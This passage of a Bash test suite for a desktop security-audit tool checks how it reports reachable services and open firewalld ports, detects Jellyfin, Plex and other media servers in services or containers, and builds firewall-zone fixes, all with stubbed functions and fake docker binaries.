        # steps, said in the problem).
        (
            fwr_fake open $'zone\tbad?zone\teth0\tipv4\tany\tport range 1025-65535/tcp'
            _stale_port_entries() { printf 'bad zone|5000/tcp\nFedoraWorkstation|5001/tcp\n'; }
            F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); F_FIX=(); CHECK_NOTE=(); _FEATURE_SEEN=()
            check_listening_services
            ozi=-1
            for ozk in "${!F_TITLE[@]}"; do [[ "${F_TITLE[ozk]}" == "The firewall opens 2 port(s) that nothing uses" ]] && ozi=$ozk; done
            [[ "${F_TITLE[0]}" == "2 service(s) can be reached from your network" && "${F_FIX[0]}" == "fix_close_ports 8096/tcp"* \
               && "${F_DETAIL[0]}" == *"from any address (zone 'bad?zone', port range 1025-65535/tcp)"* && "${F_AFFECT[0]}" == "media!|"* \
               && $ozi -gt 0 && "${F_FIX[ozi]}" == *"5001/tcp"* && "${F_FIX[ozi]}" != *bad* && "${F_DETAIL[ozi]}" == *"The fix leaves zone(s) 'bad?zone' alone"*"Close those ports by hand"* \
               && "${F_DETAIL[ozi]}" == *"5000/tcp (zone 'bad?zone')"* && "${F_AFTER[ozi]}" == *"5000/tcp: closed by hand (manual)"* ]] \
                && echo "odd-zone-name-left-to-manual"
            # Only ports in such zones: no fix, the change is manual, and the
            # port of a feature is marked as not closed by the fix ("~").
            _stale_port_entries() { printf 'bad zone|22000/tcp\n'; }
            F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); F_FIX=(); F_AFTER=(); CHECK_NOTE=(); _FEATURE_SEEN=()
            check_listening_services
            ozi=-1
            for ozk in "${!F_TITLE[@]}"; do [[ "${F_TITLE[ozk]}" == "The firewall opens 1 port(s) that nothing uses" ]] && ozi=$ozk; done
            [[ $ozi -ge 0 && -z "${F_FIX[ozi]}" && "${F_AFTER[ozi]}" == "closed in the firewall (manual)" && "${F_AFFECT[ozi]}" == *"sharing~|"* \
               && "${F_AFFECT[ozi]}" != *"sharing!|"* ]] && echo "unused-port-odd-zone-marked-manual"
        )
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=(); USE_MEDIA=1
        _proc_owner() { echo "$U"; }
        check_listening_services
        [[ ${#F_TITLE[@]} -eq 0 && "${CHECK_NOTE["check_listening_services"]}" == *"Expected: 8096/tcp Jellyfin media server, 32414/udp Plex media server"* \
           && "${CHECK_NOTE["check_listening_services"]}" != *"runs as root"* ]] && echo "media-on-expected"
        # A program named jellyfin outside Jellyfin's service is an ordinary
        # reachable service, with the media use or without.
        ( _listeners() { printf 'tcp\t0.0.0.0\t8096\tjellyfin\t4400\n'; }
          F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=(); USE_MEDIA=1; _FEATURE_SEEN=()
          check_listening_services
          [[ "${F_TITLE[0]}" == "1 service(s) can be reached from your network" && "${F_DETAIL[0]}" != *"media server"* \
             && "${CHECK_NOTE["check_listening_services"]:-}" != *"Media server ("* ]] ) && echo "media-name-alone-not-trusted"
        # Saved answers from before the media use: off, and a note says how
        # to turn it on.
        ( USE_MEDIA=0; MEDIA_UNASKED=1; F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=()
          check_listening_services
          [[ "${CHECK_NOTE["check_listening_services"]}" == *"A media server is set up here (Jellyfin is set up as a service (jellyfin.service); Plex is set up as a service of ${U}). Your saved answers are from before"*"--use media"* ]] ) \
            && ( USE_MEDIA=1; MEDIA_UNASKED=1; CHECK_NOTE=(); check_listening_services
                 [[ "${CHECK_NOTE["check_listening_services"]}" != *"saved answers are from before"* ]] ) && echo "media-unasked-note"
        # A container's published port on the ports of a media server found
        # here is named, with the note; other container ports are not. With
        # or without the containers check (Docker, or development use) both
        # are judged like any program's port.
        _media_servers() { printf 'jellyfin\tJellyfin runs in a container (docker.io/jellyfin/jellyfin)\tctr cid:0123456789ab\n'; }
        _listeners() { printf 'tcp\t0.0.0.0\t8096\tpasta\t5300\ntcp\t0.0.0.0\t5432\tpasta\t5300\n'; }
        _has_docker() { return 1; }; udev="$USE_DEV"; USE_DEV=0
        _ctr_ps_load() { _CTR_OUT=(["rootless"]=$'jelly\t0.0.0.0:8096->8096/tcp\ndb\t0.0.0.0:5432->5432/tcp'); }
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=(); USE_MEDIA=0
        check_listening_services
        [[ "${F_TITLE[0]}" == "2 service(s) can be reached from your network" \
           && "${F_DETAIL[0]}" == *"- 8096/tcp  pasta (pid 5300) for ${DESKTOP_USER}'s container jelly  on 0.0.0.0 - Jellyfin media server in a container: from any address "* \
           && "${F_DETAIL[0]}" == *"- 5432/tcp  pasta (pid 5300) for ${DESKTOP_USER}'s container db  on 0.0.0.0: from any address "* \
           && "${CHECK_NOTE["check_listening_services"]}" != *"containers check"* \
           && "${CHECK_NOTE["check_listening_services"]}" == *"Media server (Jellyfin): keep it updated"* \
           && "${CHECK_NOTE["check_listening_services"]}" != *"runs as root"* ]] && echo "media-container-port-named"
        USE_DEV=1
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=()
        check_listening_services
        [[ "${F_TITLE[*]}" == "2 service(s) can be reached from your network" \
           && "${CHECK_NOTE["check_listening_services"]}" != *"containers check"* ]] \
            && echo "rootless-ports-same-with-containers-check"
        _media_servers() { :; }
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=()
        check_listening_services
        [[ "${F_TITLE[*]}" == "2 service(s) can be reached from your network" && "${F_DETAIL[0]}" != *"media server"* \
           && "${CHECK_NOTE["check_listening_services"]:-}" != *[Mm]"edia server"* ]] \
            && echo "media-container-port-unnamed-without-server"
        # The forwarder is matched to the container by ID (its own control
        # group or its parent's, conmon for rootlessport): another
        # container's forwarder is not the server's. Without an ID, only
        # when exactly one media container found serves that port.
        (
            AUDIT_ROOT="$W/fwd-root"; rm -rf "$AUDIT_ROOT"; mkdir -p "$AUDIT_ROOT/proc/5310" "$AUDIT_ROOT/proc/5311" "$AUDIT_ROOT/proc/5320"
            printf 'Name:\trootlessport\nPPid:\t5311\n' > "$AUDIT_ROOT/proc/5310/status"
            echo "0::/user.slice/user-1000.slice/user@1000.service/user.slice/podman-1.scope" > "$AUDIT_ROOT/proc/5310/cgroup"
            echo "0::/user.slice/user-1000.slice/user@1000.service/user.slice/libpod-conmon-0123456789abcdef.scope" > "$AUDIT_ROOT/proc/5311/cgroup"
            echo "0::/system.slice/docker-fedcba9876543210.scope" > "$AUDIT_ROOT/proc/5320/cgroup"
            _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab\n'; }
            a=$(_ctr_media_for_port 8096 tcp 5310); b=$(_ctr_media_for_port 8096 tcp 5320); c=$(_ctr_media_for_port 8096 tcp 5399)
            _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cid:abcdefabcdef\n'; }
            d=$(_ctr_media_for_port 8096 tcp 5399); e=$(_ctr_media_for_port 8096 tcp 5310)
            _media_servers() { printf 'jellyfin\tx\tctr\n'; }
            f=$(_ctr_media_for_port 8096 tcp 5399)
            [[ "$a" == jellyfin && -z "$b" && "$c" == jellyfin && -z "$d" && "$e" == jellyfin && -z "$f" ]] && echo "media-forwarder-matched-by-id"
            # With the host ports the container publishes known (Jellyfin
            # with -p 9000:8096): its forwarder's port is matched against
            # those, not Jellyfin's usual ones; another container that
            # publishes 8096 is not Jellyfin.
            _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:9000/tcp,7359/udp\n'; }
            g=$(_ctr_media_for_port 9000 tcp 5310); h=$(_ctr_media_for_port 8096 tcp 5399); i=$(_ctr_media_for_port 9000 tcp 5399)
            j=$(_ctr_media_for_port 8096 tcp 5320); k=$(_ctr_media_for_port 8096 tcp 5310)
            _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:-\n'; }
            l=$(_ctr_media_for_port 8096 tcp 5399)
            [[ "$g" == jellyfin && -z "$h" && "$i" == jellyfin && -z "$j" && -z "$k" && -z "$l" ]] && echo "media-forwarder-published-ports"
        )
        # Jellyfin found as a service only: a container's port is not its.
        _media_servers() { printf 'jellyfin\tJellyfin is set up as a service (jellyfin.service)\tunit:jellyfin.service\n'; }
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); CHECK_NOTE=()
        check_listening_services
        [[ "${F_TITLE[*]}" == "2 service(s) can be reached from your network" && "${F_DETAIL[0]}" != *"Jellyfin media server"* ]] && ! _ctr_media_for_port 8096 tcp > /dev/null \
            && echo "media-forwarded-port-only-for-container-server"
        USE_DEV="$udev"
        # The firewall zone fix lists each server found, ticked with the media
        # use; firewalld's service when it has one, else the ports.
        # The firewall zone fix lists each server found, ticked with the media
        # use, with the ports it opens: the server's own, never firewalld's
        # service of that name (its plex service opens 3005 and 8324 too).
        _media_servers() { printf 'jellyfin\tx\tflatpak:org.jellyfin.JellyfinServer\nplex\ty\tunit:plexmediaserver.service\n'; }
        _fw_has_service() { [[ "$1" == jellyfin || "$1" == plex || "$1" == dhcpv6-client || "$1" == mdns ]]; }
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/media-items.txt"; printf '%s|%s\n' "$1" "$(_ui_item_part "$2" 0)" >> "$W/media-labels.txt"; echo "$1"; shift 3; done; }
        apply_change() { printf '%s\n' "$1" > "$W/media-fw.sh"; return 1; }
        rm -f "$W/media-items.txt" "$W/media-labels.txt"
        _FEATURE_SEEN=(); DETECTED=(["media"]="Jellyfin is installed (Flatpak)")
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        grep -qx 'jellyfin=on' "$W/media-items.txt" && grep -qx 'plex=on' "$W/media-items.txt" \
            && grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" && grep -q -- '--add-port=32400/tcp' "$W/media-fw.sh" \
            && grep -q -- '--add-port=32412-32414/udp' "$W/media-fw.sh" && echo "media-firewall-zone-items"
        grep -qx 'plex|Plex media server (ports 32400/tcp, 32469/tcp, 32410/udp, 32412-32414/udp, 1900/udp)' "$W/media-labels.txt" \
            && grep -qx 'jellyfin|Jellyfin media server (ports 8096/tcp, 8920/tcp, 7359/udp)' "$W/media-labels.txt" \
            && ! grep -q -- '--add-service=plex\|--add-service=jellyfin' "$W/media-fw.sh" && echo "media-zone-opens-own-ports"
        rm -f "$W/media-items.txt"; USE_MEDIA=0; DETECTED=(); _FEATURE_SEEN=()
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/media-items.txt"; shift 3; done; }
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        grep -qx 'jellyfin=off' "$W/media-items.txt" && grep -qx 'plex=off' "$W/media-items.txt" && echo "media-firewall-zone-off-without-use"
        # A media server in a container that is not running now (stopped,
        # or a Quadlet not started yet) is listed unticked, even with the
        # media use; ticked, its published ports (else its usual ones) open.
        _ctr_stopped_media() { printf 'navidrome\tdocker.io/deluan/navidrome:latest\t\nminidlna\tdocker.io/x/minidlna:1\t9200/tcp\n'; }
        rm -f "$W/media-items.txt" "$W/media-labels.txt"; USE_MEDIA=1; _FEATURE_SEEN=(); DETECTED=(["media"]="Jellyfin is installed (Flatpak)")
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/media-items.txt"; printf '%s|%s\n' "$1" "$(_ui_item_part "$2" 0)" >> "$W/media-labels.txt"; echo "$1"; shift 3; done; }
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        grep -qx 'stopped:navidrome=off' "$W/media-items.txt" && grep -qx 'stopped:minidlna=off' "$W/media-items.txt" && grep -qx 'jellyfin=on' "$W/media-items.txt" \
            && grep -q '^stopped:navidrome|Navidrome media server in a container that is not running now (docker.io/deluan/navidrome:latest; ports 4533/tcp)' "$W/media-labels.txt" \
            && grep -q -- '--add-port=4533/tcp' "$W/media-fw.sh" && grep -q -- '--add-port=9200/tcp' "$W/media-fw.sh" && ! grep -q -- '--add-port=8200/tcp' "$W/media-fw.sh" \
            && echo "media-stopped-container-in-zone-fix"
        # Ticked, it is remembered under the server's own key (as when it
        # runs): a tick saved for the running server shows here ticked.
        ( _expected_item_saved() { [[ "$2" == navidrome ]]; }
          _ctr_stopped_media() { printf 'navidrome\tdocker.io/deluan/navidrome:latest\t\n'; }
          rm -f "$W/media-items.txt"; USE_MEDIA=0; _FEATURE_SEEN=()
          fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
          grep -qx 'stopped:navidrome=on' "$W/media-items.txt" ) && echo "media-stopped-ticked-under-server-key"
        # A server in a running container that publishes other host ports
        # (-p 9000:8096): those are listed, not its usual ones (only when
        # the engine listed none, or for a service or Flatpak); a published
        # port that is not one of the server's usual ones is in an unticked
        # row of its own (opened here, as the stub ticks every row); its
        # forwarder's port is named as the server.
        _ctr_stopped_media() { :; }
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:9000/tcp,7359/udp\n'; }
        # With another container on 8096 that port has a row of its own, in
        # that container's name, and never starts ticked for Jellyfin's sake.
        rm -f "$W/media-items.txt" "$W/media-labels.txt" "$W/media-fw.sh"; USE_MEDIA=1; _FEATURE_SEEN=()
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        grep -qx 'port:8096/tcp=off' "$W/media-items.txt" && grep -qx 'jellyfin=on' "$W/media-items.txt" && grep -qx 'other:jellyfin=off' "$W/media-items.txt" \
            && grep -qF "port:8096/tcp|Keep 8096/tcp open for pasta (pid 5300) for ${DESKTOP_USER}'s container jelly (listening now" "$W/media-labels.txt" \
            && echo "zone-other-container-port-own-row-unticked"
        # Jellyfin's own forwarder on 9000: its rows have the port, and with
        # every row ticked 8096 is not opened.
        _listeners() { printf 'tcp\t0.0.0.0\t9000\tpasta\t5300\ntcp\t0.0.0.0\t5432\tpasta\t5300\n'; }
        rm -f "$W/media-items.txt" "$W/media-labels.txt" "$W/media-fw.sh"; USE_MEDIA=1; _FEATURE_SEEN=()
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        ! grep -q '^port:9000/tcp=' "$W/media-items.txt" && grep -qx 'jellyfin|Jellyfin media server (ports 7359/udp)' "$W/media-labels.txt" && grep -qx 'jellyfin=on' "$W/media-items.txt" \
            && grep -qx "other:jellyfin|Jellyfin media server: ports 9000/tcp published by its container, not the server's usual ports - tick only if other devices should reach it on them" "$W/media-labels.txt" \
            && grep -qx 'other:jellyfin=off' "$W/media-items.txt" \
            && grep -q -- '--add-port=9000/tcp' "$W/media-fw.sh" && grep -q -- '--add-port=7359/udp' "$W/media-fw.sh" && ! grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" \
            && [[ "$(_media_open_ports jellyfin ctr cid:0123456789ab cport:0123456789ab:-)" == "8096/tcp 8920/tcp 7359/udp" \
                  && "$(_media_open_ports jellyfin ctr cid:0123456789ab)" == "8096/tcp 8920/tcp 7359/udp" \
                  && "$(_media_open_ports jellyfin unit:jellyfin.service ctr cid:0123456789ab cport:0123456789ab:9000/tcp)" == "9000/tcp 8096/tcp 8920/tcp 7359/udp" \
                  && "$(_listener_known pasta 9000 tcp)" == "Jellyfin media server in a container" ]] \
            && ! USE_MEDIA=0 _listener_known pasta 9000 tcp > /dev/null && ! _listener_known pasta 5432 tcp > /dev/null \
            && echo "media-running-container-published-ports"
        _listeners() { printf 'tcp\t0.0.0.0\t8096\tpasta\t5300\ntcp\t0.0.0.0\t5432\tpasta\t5300\n'; }
        # Only the server's usual ports start ticked: a published 22/tcp
        # (-p 22:22) is in the unticked row, a wide range (-p 1025-65535:80)
        # is never opened. Nothing the zone may not open by itself (a wide
        # range a stopped container publishes) is written to the script.
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:8096/tcp,1025-65535/tcp,22/tcp\n'; }
        _ctr_stopped_media() { printf 'navidrome\tdocker.io/deluan/navidrome:latest\t2000-9000/tcp 9300/tcp\n'; }
        rm -f "$W/media-items.txt" "$W/media-labels.txt" "$W/media-fw.sh"; USE_MEDIA=1; _FEATURE_SEEN=()
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        grep -qx 'jellyfin=on' "$W/media-items.txt" && grep -qx 'other:jellyfin=off' "$W/media-items.txt" \
            && grep -qx 'jellyfin|Jellyfin media server (ports 8096/tcp; 1025-65535/tcp published too, a range too wide to open here (open it by hand if needed))' "$W/media-labels.txt" \
            && grep -q "^other:jellyfin|Jellyfin media server: ports 22/tcp published by its container, not the server's usual ports - tick only if" "$W/media-labels.txt" \
            && grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" && grep -q -- '--add-port=22/tcp' "$W/media-fw.sh" && grep -q -- '--add-port=9300/tcp' "$W/media-fw.sh" \
            && ! grep -q -- '--add-port=1025-65535/[a-z]*; }\|--add-port=2000-9000' "$W/media-fw.sh" && echo "media-published-unusual-ports-unticked"
        _ctr_stopped_media() { :; }
        # A running container that publishes only a wide range gets no row,
        # but the fix says which range it left unopened.
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:1025-65535/tcp\n'; }
        apply_change() { printf '%s\n' "$1" > "$W/media-fw.sh"; printf '%s\n' "${CHANGE_WARN[@]}" > "$W/media-warn.txt"; return 1; }
        rm -f "$W/media-items.txt" "$W/media-labels.txt" "$W/media-fw.sh" "$W/media-warn.txt"; USE_MEDIA=1; _FEATURE_SEEN=(); CHANGE_WARN=()
        fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
        ! grep -q '^jellyfin\|^other:jellyfin' "$W/media-labels.txt" && ! grep -q -- '--add-port=1025-65535/[a-z]*; }' "$W/media-fw.sh" \
            && grep -qF 'not opened: a wide range|Not opened in the zone: Jellyfin media server: its container publishes only 1025-65535/tcp - a range too wide to open here.' "$W/media-warn.txt" \
            && echo "media-wide-range-only-said"
        apply_change() { printf '%s\n' "$1" > "$W/media-fw.sh"; return 1; }
        # A container that publishes no port to other devices opens nothing
        # by itself: listed unticked ("publishes no ports"); one on the
        # host's network opens its usual ports; a port published on a
        # loopback address only (127.0.0.1) is not opened, and said. The
        # Expected store is real here: Jellyfin was ticked by an earlier run
        # (when its container published ports), and that tick does not tick
        # the row of a container that publishes none, nor is it dropped.
        ( STATE_DIR="$W/media-exp-state"; rm -rf "$STATE_DIR"; mkdir -p "$STATE_DIR"; : > "$STATE_DIR/expected"; chmod 600 "$STATE_DIR/expected"
        KEPT_FILE=""; kept_load; FINDINGS_FILE=""
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
        CURRENT_CHECK=check_firewall; finding medium "The firewall lets in far more than this PC needs" d m true; CURRENT_CHECK=""; CURRENT_FINDING=0
        _XP_LIST="what stays reachable" expected_items_save 0 "jellyfin" jellyfin; _XP_LIST=""
        n0=0; _XP_LIST="what stays reachable" _expected_item_saved 0 jellyfin && n0=1; _XP_LIST=""
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/media-items.txt"; printf '%s|%s\n' "$1" "$(_ui_item_part "$2" 0)" >> "$W/media-labels.txt"; [[ "$3" == on ]] && echo "$1"; shift 3; done; }
        mz() { rm -f "$W/media-items.txt" "$W/media-labels.txt" "$W/media-fw.sh"; USE_MEDIA=1; _FEATURE_SEEN=(); _expected_pending_drop; fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0; }
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:-\n'; }; mz
        n1=0; grep -qx 'jellyfin=off' "$W/media-items.txt" && grep -q '^jellyfin|Jellyfin media server: its container publishes no ports to other devices - tick it only if' "$W/media-labels.txt" \
            && ! grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" && [[ $n0 -eq 1 && $'\n'"$_XP_P_OFF" != *$'\n'"jellyfin"$'\n'* ]] \
            && _XP_LIST="what stays reachable" _expected_item_saved 0 jellyfin && n1=1
        _XP_LIST=""
        [[ $n1 -eq 1 ]] || printf 'no-ports media row gave: n0=%s items=%s off=%s\n' "$n0" "$(paste -sd' ' "$W/media-items.txt" 2>/dev/null)" "${_XP_P_OFF//$'\n'/ }"
        # The zone opens 8096 (here another program's): its own row is
        # offered, as for any open port, ticked; kept, never added again.
        ( fwr_zones 'FedoraWorkstation|default,active|default|enp5s0||0|1025-65535/tcp||ssh|1025-65535/tcp 8096/tcp|'
          mz
          n5=0; grep -qx 'jellyfin=off' "$W/media-items.txt" && grep -qx 'port:8096/tcp=on' "$W/media-items.txt" \
              && grep -q '^port:8096/tcp|Keep 8096/tcp open' "$W/media-labels.txt" && ! grep -q -- '--remove-port=8096/tcp' "$W/media-fw.sh" \
              && grep -qF -- '--remove-port=1025-65535/tcp; }' "$W/media-fw.sh" && n5=1
          ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/media-items.txt"; echo "$1"; shift 3; done; }
          mz
          [[ $n5 -eq 1 && "$(grep -c -- '--add-port=8096/tcp; }' "$W/media-fw.sh")" -eq 0 ]] || n5=0
          [[ $n5 -eq 1 ]] || printf 'no-ports media with 8096 open gave: %s\n' "$(paste -sd' ' "$W/media-items.txt" 2>/dev/null)"
          [[ $n5 -eq 1 ]] && echo "media-no-ports-open-port-own-row" )
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/media-items.txt"; printf '%s|%s\n' "$1" "$(_ui_item_part "$2" 0)" >> "$W/media-labels.txt"; [[ "$3" == on ]] && echo "$1"; shift 3; done; }
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:- cnet:0123456789ab:host\n'; }; mz
        n2=0; grep -qx 'jellyfin=on' "$W/media-items.txt" && grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" && n2=1
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:9000/tcp clo:0123456789ab:8920/tcp\n'; }; mz
        n3=0; grep -qx "jellyfin|Jellyfin media server: ports 9000/tcp published by its container, not the server's usual ports; 8920/tcp published only on this PC (a loopback address), not opened - tick only if other devices should reach it on them" "$W/media-labels.txt" \
            && grep -qx 'jellyfin=off' "$W/media-items.txt" && ! grep -q -- '--add-port=9000/tcp' "$W/media-fw.sh" && ! grep -q -- '--add-port=8920/tcp' "$W/media-fw.sh" && n3=1
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:- clo:0123456789ab:8096/tcp,8920/tcp\n'; }; mz
        n4=0; grep -qx 'jellyfin=off' "$W/media-items.txt" && grep -q '^jellyfin|Jellyfin media server: its container publishes no ports to other devices; 8096/tcp, 8920/tcp published only on this PC' "$W/media-labels.txt" \
            && ! grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" && n4=1
        # On another container's network: its ports are not known, and it
        # is listed unticked the same way.
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab cport:0123456789ab:- cnet:0123456789ab:other\n'; }; mz
        n6=0; grep -qx 'jellyfin=off' "$W/media-items.txt" && grep -q "^jellyfin|Jellyfin media server: its container uses another container's network, so the ports it uses are not known - tick it only if" "$W/media-labels.txt" \
            && ! grep -q -- '--add-port=8096/tcp' "$W/media-fw.sh" && [[ $'\n'"$_XP_P_OFF" != *$'\n'"jellyfin"$'\n'* ]] \
            && _XP_LIST="what stays reachable" _expected_item_saved 0 jellyfin && n6=1
        _XP_LIST=""
        _media_open_ports jellyfin ctr cid:0123456789ab cport:0123456789ab:- > /dev/null; s1=$?
        _media_open_ports jellyfin ctr cid:0123456789ab cport:0123456789ab:- cnet:0123456789ab:host > /dev/null; s2=$?
        _media_open_ports jellyfin unit:jellyfin.service ctr cid:0123456789ab cport:0123456789ab:- > /dev/null; s3=$?
        [[ "$n1$n2$n3$n4" == 1111 && $s1 -eq 2 && $s2 -eq 0 && $s3 -eq 0 ]] && echo "media-container-without-ports-not-opened"
        [[ $n6 -eq 1 ]] && echo "media-shared-network-listed-unticked" )
        unset -f _ctr_stopped_media
    )
    # Which media containers are not running: listed by "ps -a" (with an
    # ID) with a state that is not running, and not found running in
    # another way.
    (
        _ctr_images() {
            [[ "${1:-}" == -a ]] || return 0
            printf 'running\tdocker.io/jellyfin/jellyfin:latest\t0123456789ab\t-\nstopped\tdocker.io/emby/embyserver:latest\tfedcba987654\t9000/tcp\n'
            printf 'stopped\tdocker.io/jellyfin/jellyfin:10\tabcdefabcdef\t-\nstopped\tdocker.io/x/navidrome:1\nstopped\tx/postgres\taaaaaaaaaaaa\t-\nrunning\tdocker.io/x/minidlna:1\tbbbbbbbbbbbb\t-\n'
        }
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab\n'; }
        [[ "$(_ctr_stopped_media)" == $'emby\tdocker.io/emby/embyserver:latest\t9000/tcp' ]] && echo "media-stopped-containers-listed"
    )
    # Each engine is asked once for them ("ps -a" with a state column);
    # created, exited, paused and the like are not running. One that
    # publishes its ports on a loopback address only is left out (no other
    # device would reach it).
    (
        mkdir -p "$W/ps-bin"; : > "$W/ps.log"
        printf '#!/bin/bash\necho "docker $*" >> "%s"\nif [ "$*" = "ps -a --format {{.State}} {{.Image}} {{.ID}} @@{{.Ports}}" ]; then\n' "$W/ps.log" > "$W/ps-bin/docker"
        printf 'echo "running docker.io/jellyfin/jellyfin:latest 0123456789ab @@0.0.0.0:9000->8096/tcp"\necho "exited docker.io/emby/embyserver:latest fedcba987654 @@0.0.0.0:9100->8096/tcp"\n' >> "$W/ps-bin/docker"
        printf 'echo "created docker.io/deluan/navidrome:1 abcdefabcdef @@"\necho "paused docker.io/x/minidlna:1 bbbbbbbbbbbb @@"\n' >> "$W/ps-bin/docker"
        printf 'echo "exited docker.io/plexinc/pms-docker:1 cccccccccccc @@127.0.0.1:32400->32400/tcp"\nfi\n' >> "$W/ps-bin/docker"
        chmod 755 "$W/ps-bin/docker"
        PATH="$W/ps-bin:$PATH"; DESKTOP_USER=""
        _have() { [[ "$1" == docker ]]; }; _unit_active() { [[ "$1" == docker.service ]]; }
        _media_servers() { printf 'jellyfin\tx\tctr cid:0123456789ab\n'; }
        out=$(_ctr_stopped_media)
        [[ "$out" == $'navidrome\tdocker.io/deluan/navidrome:1\t\nemby\tdocker.io/emby/embyserver:latest\t9100/tcp\nminidlna\tdocker.io/x/minidlna:1\t' \
           && "$(cat "$W/ps.log")" == "docker ps -a --format {{.State}} {{.Image}} {{.ID}} @@{{.Ports}}" ]] \
            && echo "media-stopped-one-ps-per-engine" || printf 'stopped containers gave: %s\n' "$out" "$(cat "$W/ps.log")"
    )
    # "ps" lists a paused container too: it (and a stopping one) is not
    # running, so it is listed with the ones not running. A container on
    # another container's network takes that one's mode when it is the
    # host's; else its ports are not known (not "publishes no ports").
    (
        mkdir -p "$W/ps2-bin"
        cat > "$W/ps2-bin/docker" << 'DOCKER'
#!/bin/bash
case "$*" in
    "ps --format {{.State}} {{.Image}} {{.ID}} @@{{.Ports}}"|"ps -a --format {{.State}} {{.Image}} {{.ID}} @@{{.Ports}}")
        echo "running docker.io/jellyfin/jellyfin:latest 0123456789ab @@0.0.0.0:9000->8096/tcp"
        echo "paused docker.io/x/minidlna:1 bbbbbbbbbbbb @@0.0.0.0:8200->8200/tcp"
        echo "stopping docker.io/emby/embyserver:latest fedcba987654 @@0.0.0.0:9100->8096/tcp"
        echo "running docker.io/deluan/navidrome:1 dddddddddddd @@"
        echo "running docker.io/plexinc/pms-docker:1 cccccccccccc @@"
        echo "running docker.io/x/helper:1 eeeeeeeeeeee @@" ;;
    "inspect --format {{.Id}} {{.HostConfig.NetworkMode}} "*)
        echo "0123456789ab bridge"; echo "bbbbbbbbbbbb bridge"; echo "fedcba987654 bridge"
        echo "dddddddddddd container:eeeeeeeeeeee0000"; echo "cccccccccccc container:0123456789ab"; echo "eeeeeeeeeeee host" ;;
esac
exit 0
DOCKER
        chmod 755 "$W/ps2-bin/docker"
        PATH="$W/ps2-bin:$PATH"; DESKTOP_USER=""
        _have() { [[ "$1" == docker ]]; }; _unit_active() { [[ "$1" == docker.service ]]; }
        _unit_state() { echo disabled; }; _flatpak_installed() { return 1; }
        eval "$(sed -n '/^_media_servers() {/,/^}/p' "$HERE/../lib/wizard.sh")"
        _MEDIA_LOOKED=0; ms=$(_media_servers | cut -f1,3)
        st=$(_ctr_stopped_media)
        p3=$(_media_open_ports plex ctr cid:cccccccccccc cport:cccccccccccc:- cnet:cccccccccccc:other); r3=$?
        [[ "$st" == $'emby\tdocker.io/emby/embyserver:latest\t9100/tcp\nminidlna\tdocker.io/x/minidlna:1\t8200/tcp' && "$ms" != *minidlna* && "$ms" != *emby* ]] \
            && echo "media-paused-container-not-running" || printf 'paused containers gave: %s\n' "$ms" "$st"
        [[ "$ms" == $'navidrome\tctr cid:dddddddddddd cport:dddddddddddd:- cnet:dddddddddddd:host\njellyfin\tctr cid:0123456789ab cport:0123456789ab:9000/tcp\nplex\tctr cid:cccccccccccc cport:cccccccccccc:- cnet:cccccccccccc:other' \
           && $r3 -eq 3 && "$p3" == "32400/tcp 32469/tcp 32410/udp 32412-32414/udp 1900/udp" ]] \
            && echo "media-container-network-of-another" || printf 'shared network gave: %s\n' "$ms" "$p3 ($r3)"
    )

    # Expected: any problem can be marked Expected. It no longer counts (no
    # score loss, not in the fix list) but stays in the results; it counts
    # again when it gets worse; old "kept" entries carry over.
    (
